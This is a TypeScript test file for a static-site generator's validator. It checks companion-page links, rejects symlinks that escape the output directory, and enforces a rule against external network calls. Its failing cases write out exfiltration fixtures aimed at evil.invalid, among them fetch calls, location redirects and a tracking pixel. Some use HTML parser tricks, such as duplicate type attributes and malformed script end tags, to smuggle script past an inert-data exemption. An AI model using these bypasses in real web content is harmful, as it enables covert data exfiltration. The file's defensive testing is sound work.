    // Shared stylesheet exposes all companion/CTA/strip selectors
    for (const selector of [
      '.site-nav-companions',
      '.site-nav-companions-label',
      '.site-nav-companions a',
      '.companion-banner',
      '.companion-banner-copy',
      '.companion-banner-title',
      '.companion-cta',
      '.surface-card-actions',
    ]) {
      expect(SITE_STYLE_CSS, `missing CSS rule ${selector}`).toContain(selector);
    }

    // 1. Absent companions: no .site-nav-companions, no .surface-card-actions, preserves "Open <Surface> page"
    const absentDir = makeTempDir('syzygy-site-comp-absent-');
    const absentFix = makeValidSiteFixture(absentDir, {
      capture: {
        contract: SITE_CONTRACT_VERSION,
        project: { name: 'demo-git-null', path: path.join(path.dirname(absentDir), `${path.basename(absentDir)}-subj`), kind: 'git' },
        revision: REV,
        uncommitted: null,
        behindRemote: 0,
        capturedAt: '2026-12-26T10:00:00Z',
        captureId: TEST_CAPTURE_ID,
        madeBy: { tool: 'syzygy', provider: 'none' },
      },
    });
    expect(detectSiteCompanions(absentDir).all).toEqual([]);
    const absentIndex = fs.readFileSync(path.join(absentDir, 'index.html'), 'utf8');
    expect(absentIndex).not.toContain('site-nav-companions');
    expect(absentIndex).not.toContain('surface-card-actions');
    expect(absentIndex).toContain('Open Polaris page');
    expect(absentIndex).toContain('Open Trajectory page');
    expect(absentIndex).toContain('Open Orrery page');
    // Git uncommitted:null carries explanatory SEC-5 title attribute while keeping exact unknown label & Check 1 freshness
    expect(absentIndex).toContain(
      '<span title="One or more tracked credential-bearing files matched index size and were not opened under SEC-5">Uncommitted excluded: <span class="label unknown">unknown</span></span>',
    );
    expect(verifyHeaderMetaFreshness(absentDir, absentIndex, absentFix.capture, { pageRel: 'index.html' }).ok).toBe(true);
    expect(checkSite(absentDir).passed).toBe(true);

    // 2. All 3 interactive companion bundles present (offline Folio + Work Atlas + 3D City):
    const fullDir = makeTempDir('syzygy-site-comp-full-');
    makeValidSiteFixture(fullDir);
    writeFileAtomic(
      path.join(fullDir, 'polaris', 'folio', 'index.html'),
      '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Folio</title></head><body><script src="edition.js"></script><script>const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg"); void svg;</script></body></html>\n',
    );
    writeFileAtomic(
      path.join(fullDir, 'polaris', 'folio', 'edition.js'),
      'window.POLARIS_EDITION = {"code":"fetch(\\"https://example.invalid\\")"};\n',
    );
    writeFileAtomic(
      path.join(fullDir, 'trajectory', 'atlas', 'index.html'),
      '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Work Atlas</title></head><body><script id="observations" type="application/json">{"iri":"https://ontological.tze.how/x"}</script></body></html>\n',
    );
    writeFileAtomic(
      path.join(fullDir, 'orrery', 'city', 'index.html'),
      '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>3D City</title></head><body><script type="text/plain" id="orrery-bootstrap" data-encoding="gzip-base64">https://ontological.tze.how/bootstrap</script><script>const div = document.createElementNS("http://www.w3.org/1999/xhtml", "div"); void div;</script></body></html>\n',
    );

    const detected = detectSiteCompanions(fullDir);
    expect(detected.all.map((c) => c.id)).toEqual(['folio', 'atlas', 'city']);
    expect(companionHref('.', 'front', detected.polarisFolio!)).toBe('polaris/folio/index.html');
    expect(companionHref('..', 'polaris', detected.polarisFolio!)).toBe('folio/index.html');
    expect(companionHref('..', 'trajectory', detected.polarisFolio!)).toBe('../polaris/folio/index.html');

    // Re-render Polaris, Trajectory, and Overview index.html with companions present
    expect(renderPolarisPage(fullDir).ok).toBe(true);
    expect(renderTrajectoryPage(fullDir).ok).toBe(true);
    expect(joinSite(fullDir).ok).toBe(true);

    const frontHtml = fs.readFileSync(path.join(fullDir, 'index.html'), 'utf8');
    expect(frontHtml).toContain('class="site-nav-companions"');
    expect(frontHtml).toContain('<a href="polaris/folio/index.html">Folio</a>');
    expect(frontHtml).toContain('<a href="trajectory/atlas/index.html">Work Atlas</a>');
    expect(frontHtml).toContain('<a href="orrery/city/index.html">3D City</a>');
    expect(frontHtml).toContain(
      '<p class="surface-card-actions"><a class="companion-cta" href="polaris/folio/index.html">Open Polaris Folio &rarr;</a> <a href="polaris/index.html">Open Polaris ledger</a></p>',
    );
    expect(frontHtml).toContain(
      '<p class="surface-card-actions"><a class="companion-cta" href="trajectory/atlas/index.html">Open Trajectory Work Atlas &rarr;</a> <a href="trajectory/index.html">Open Trajectory ledger</a></p>',
    );
    expect(frontHtml).toContain(
      '<p class="surface-card-actions"><a class="companion-cta" href="orrery/city/index.html">Open Orrery 3D Codebase City &rarr;</a> <a href="orrery/index.html">Open Orrery ledger</a></p>',
    );

    const checkAll = checkSite(fullDir);
    expect(checkAll.passed, checkAll.checks.flatMap((c) => c.failures).join('\n')).toBe(true);

    // 3. Partial companion presence (only Folio): Folio gets CTA, Trajectory/Orrery keep "Open ... page"
    const partialDir = makeTempDir('syzygy-site-comp-partial-');
    makeValidSiteFixture(partialDir);
    writeFileAtomic(
      path.join(partialDir, 'polaris', 'folio', 'index.html'),
      '<!doctype html><html lang="en"><head><title>Folio</title></head><body>Folio</body></html>\n',
    );
    expect(joinSite(partialDir).ok).toBe(true);
    const partialFront = fs.readFileSync(path.join(partialDir, 'index.html'), 'utf8');
    expect(partialFront).toContain('<a href="polaris/folio/index.html">Folio</a>');
    expect(partialFront).not.toContain('Work Atlas');
    expect(partialFront).not.toContain('3D City');
    expect(partialFront).toContain('Open Polaris Folio &rarr;');
    expect(partialFront).toContain('Open Polaris ledger');
    expect(partialFront).toContain('Open Trajectory page');
    expect(partialFront).toContain('Open Orrery page');
    expect(checkSite(partialDir).passed).toBe(true);

    // 4. Symlinks pointing outside outDir MUST be refused by detectSiteCompanions!
    const symScratch = makeTempDir('syzygy-site-comp-symlink-');
    const symSite = path.join(symScratch, 'site');
    const outsideDir = path.join(symScratch, 'outside');
    makeValidSiteFixture(symSite);
    writeFileAtomic(path.join(outsideDir, 'index.html'), '<!doctype html><html><body>outside</body></html>\n');
    // File symlink escaping outDir
    fs.mkdirSync(path.join(symSite, 'polaris', 'folio'), { recursive: true });
    fs.symlinkSync(path.join(outsideDir, 'index.html'), path.join(symSite, 'polaris', 'folio', 'index.html'));
    // Directory symlink escaping outDir
    fs.symlinkSync(outsideDir, path.join(symSite, 'trajectory', 'atlas'));
    fs.symlinkSync(outsideDir, path.join(symSite, 'orrery', 'city'));

    const symDetected = detectSiteCompanions(symSite);
    expect(symDetected.polarisFolio).toBeNull();
    expect(symDetected.trajectoryAtlas).toBeNull();
    expect(symDetected.orreryCity).toBeNull();
    expect(symDetected.all).toEqual([]);
    expect(joinSite(symSite).ok).toBe(true);
    const symFront = fs.readFileSync(path.join(symSite, 'index.html'), 'utf8');
    expect(symFront).not.toContain('site-nav-companions');
    expect(symFront).not.toContain('companion-cta');

    // 5. Calling detectSiteCompanions through a symlinked outDir alias resolves the root and detects contained companions
    const aliasLink = path.join(symScratch, 'full-site-alias');
    fs.symlinkSync(fullDir, aliasLink);
    const aliasDetected = detectSiteCompanions(aliasLink);
    expect(aliasDetected.all.map((c) => c.id)).toEqual(['folio', 'atlas', 'city']);
  });

  it('enforces surgical Check 7 precision: permits inert data scripts, strict window JSON bundles, and W3C SVG/XHTML XML namespaces while rejecting every bypass attempt', () => {
    // Positive cases that MUST PASS Check 7 (and full 7/7 checkSite):
    const passCases: readonly { readonly name: string; readonly setup: (dir: string) => void }[] = [
      {
        name: 'inert application/json data script with external IRI string',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'trajectory', 'atlas', 'index.html'),
            '<!doctype html><html lang="en"><body><script id="observations" type="application/json">{"iri":"https://ontological.tze.how/x"}</script></body></html>\n',
          );
        },
      },
      {
        name: 'inert application/ld+json and application/json; charset=utf-8 and text/plain data scripts',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body>' +
              '<script type="application/ld+json">{"@context":"https://schema.org"}</script>' +
              '<script type="application/json; charset=utf-8">{"iri":"https://ontological.tze.how/y"}</script>' +
              '<script type="text/plain" id="orrery-bootstrap" data-encoding="gzip-base64">https://ontological.tze.how/z</script>' +
              '</body></html>\n',
          );
        },
      },
      {
        name: 'pure window.POLARIS_EDITION JSON data file containing quoted fetch/URL code strings',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'polaris', 'folio', 'edition.js'),
            'window.POLARIS_EDITION = {"code":"fetch(\\"https://example.invalid\\")","nested":[1,"wss://example.invalid"]};\n',
          );
        },
      },
      {
        name: 'pure globalThis object JSON data file without trailing semicolon',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'trajectory', 'atlas', 'rows.js'),
            '  globalThis.ATLAS_DATA = {"rows":[{"iri":"https://ontological.tze.how/x"}]}  ',
          );
        },
      },
      {
        name: 'executable script using exact W3C SVG and XHTML DOM XML namespace constants',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script>' +
              'const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg");' +
              'const div = document.createElementNS(\'http://www.w3.org/1999/xhtml\', \'div\');' +
              'void svg; void div;' +
              '</script></body></html>\n',
          );
        },
      },
    ];

    for (const tc of passCases) {
      const dir = makeTempDir('syzygy-site-c7-pass-');
      makeValidSiteFixture(dir);
      tc.setup(dir);
      const report = checkSite(dir);
      expect(report.passed, `PASS case "${tc.name}" failed: ${report.checks.flatMap((c) => c.failures).join('; ')}`).toBe(true);
      expect(report.checks.find((c) => c.id === 7)!.passed, tc.name).toBe(true);
    }

    // Adversarial negative cases that MUST FAIL Check 7:
    const failCases: readonly { readonly name: string; readonly setup: (dir: string) => void }[] = [
      {
        name: 'application/json script with external src attribute',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'trajectory', 'atlas', 'index.html'),
            '<!doctype html><html lang="en"><body><script type="application/json" src="https://evil.invalid/x.json"></script></body></html>\n',
          );
        },
      },
      {
        name: 'text/plain script with protocol-relative src attribute',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script type="text/plain" src="//evil.invalid/x.txt"></script></body></html>\n',
          );
        },
      },
      {
        name: 'executable type="module" script with external URL',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script type="module">const x = "https://example.invalid"; void x;</script></body></html>\n',
          );
        },
      },
      {
        name: 'type="importmap" script with external URL is NOT exempt',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script type="importmap">{"imports":{"a":"https://evil.invalid/a.js"}}</script></body></html>\n',
          );
        },
      },
      {
        name: 'tampered edition.js with trailing fetch() statement',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'polaris', 'folio', 'edition.js'),
            'window.POLARIS_EDITION = {}; fetch("https://evil.invalid");\n',
          );
        },
      },
      {
        name: 'tampered edition.js with trailing fetch() followed by object literal',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'polaris', 'folio', 'edition.js'),
            'window.POLARIS_EDITION = {}; fetch("https://evil.invalid"); ({});\n',
          );
        },
      },
      {
        name: 'tampered edition.js with non-JSON JS expression value calling fetch()',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'polaris', 'folio', 'edition.js'),
            'window.POLARIS_EDITION = { a: fetch("https://evil.invalid") };\n',
          );
        },
      },
      {
        name: 'W3C SVG namespace subpath http://www.w3.org/2000/svg/evil is NOT exempt',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script>const x = "http://www.w3.org/2000/svg/evil"; void x;</script></body></html>\n',
          );
        },
      },
      {
        name: 'W3C XHTML namespace with query string is NOT exempt',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script>const x = "http://www.w3.org/1999/xhtml?leak=1"; void x;</script></body></html>\n',
          );
        },
      },
      {
        name: 'fetch() targeting W3C SVG namespace URL still fails Check 7 via API check',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script>fetch("http://www.w3.org/2000/svg");</script></body></html>\n',
          );
        },
      },
      {
        name: 'window.location array assignment bypasses navigation via [PutForwards=href]',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'polaris', 'folio', 'nav.js'),
            'window.location = ["https://evil.invalid/exfil"];\n',
          );
        },
      },
      {
        name: 'globalThis.location javascript: array assignment is rejected',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'polaris', 'folio', 'nav2.js'),
            'globalThis.location = ["javascript:fetch(\\"https://evil.invalid/exfil\\")"];\n',
          );
        },
      },
      {
        name: 'window.location object assignment is rejected by forbidden property blocklist',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'polaris', 'folio', 'nav3.js'),
            'window.location = {"href":"https://evil.invalid/exfil"};\n',
          );
        },
      },
      {
        name: 'window.onload event property assignment is rejected',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'polaris', 'folio', 'nav4.js'),
            'window.onload = {"url":"https://evil.invalid/exfil"};\n',
          );
        },
      },
      {
        name: 'window array JSON assignment is rejected (objects only)',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'polaris', 'folio', 'arr.js'),
            'window.CUSTOM_ARR = ["https://evil.invalid/exfil"];\n',
          );
        },
      },
      {
        name: 'inline on* handler using window.DATA object assignment is NOT exempt',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body onload=\'window.DATA={"u":"https://evil.invalid/exfil"}\'></body></html>\n',
          );
        },
      },
      {
        name: 'inline <script> using window.DATA object assignment is NOT exempt',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script>window.DATA = {"u":"https://evil.invalid/exfil"};</script></body></html>\n',
          );
        },
      },
      {
        name: 'duplicate type attribute on <script> (text/javascript then application/json) uses HTML5 first-wins and fails Check 7',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script type="text/javascript" type="application/json">fetch("https://evil.invalid/exfil")</script></body></html>\n',
          );
        },
      },
      {
        name: 'duplicate type attribute on <script> (empty then application/json) fails Check 7',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script type="" type="application/json">fetch("https://evil.invalid/exfil")</script></body></html>\n',
          );
        },
      },
      {
        name: 'HTML5 </script x> end-tag closes inert JSON script before trailing executable <script>',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script type="application/json">{}</script x><script>fetch("https://evil.invalid/exfil")</script></body></html>\n',
          );
        },
      },
      {
        name: 'HTML5 </script/> end-tag closes inert JSON script before trailing external <img>',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script type="application/json">{}</script/><img src="https://evil.invalid/pixel.png"><script></script></body></html>\n',
          );
        },
      },
      {
        name: 'HTML5 script-data double-escaped <!--<script></script> state cannot smuggle fetch() inside bogus inert script',
        setup: (dir) => {
          writeFileAtomic(
            path.join(dir, 'orrery', 'city', 'index.html'),
            '<!doctype html><html lang="en"><body><script>let a="<!--<script></script><script type=\\"application/json\\">";fetch("https://evil.invalid/exfil");//</script></script></body></html>\n',
          );
        },
      },
    ];

    for (const tc of failCases) {
      const dir = makeTempDir('syzygy-site-c7-fail-');
      makeValidSiteFixture(dir);
      tc.setup(dir);
      const report = checkSite(dir);
      expect(report.passed, `FAIL case "${tc.name}" must fail checkSite`).toBe(false);
      const c7 = report.checks.find((c) => c.id === 7)!;
      expect(c7.passed, `FAIL case "${tc.name}" must fail Check 7`).toBe(false);
      expect(c7.failures.length, tc.name).toBeGreaterThan(0);
    }

    // SEC-5 Check 5 MUST still catch secrets inside Check-7-exempt edition.js and application/json scripts!
    const sec5Dir = makeTempDir('syzygy-site-c7-sec5-');
    makeValidSiteFixture(sec5Dir);
    const leakedSecret = 'ghp_CompanionDataSecretLeak1234567890';
    writeFileAtomic(
      path.join(sec5Dir, 'polaris', 'folio', 'edition.js'),
      `window.POLARIS_EDITION = {"token":"${leakedSecret}"};\n`,
    );
    const sec5Report = checkSite(sec5Dir);
    expect(sec5Report.passed).toBe(false);
    expect(sec5Report.checks.find((c) => c.id === 7)!.passed).toBe(true);
    const sec5C5 = sec5Report.checks.find((c) => c.id === 5)!;
    expect(sec5C5.passed).toBe(false);
    expect(sec5C5.failures.join('\n')).toContain('polaris/folio/edition.js');
    expect(sec5C5.failures.join('\n')).not.toContain(leakedSecret);
  });
});
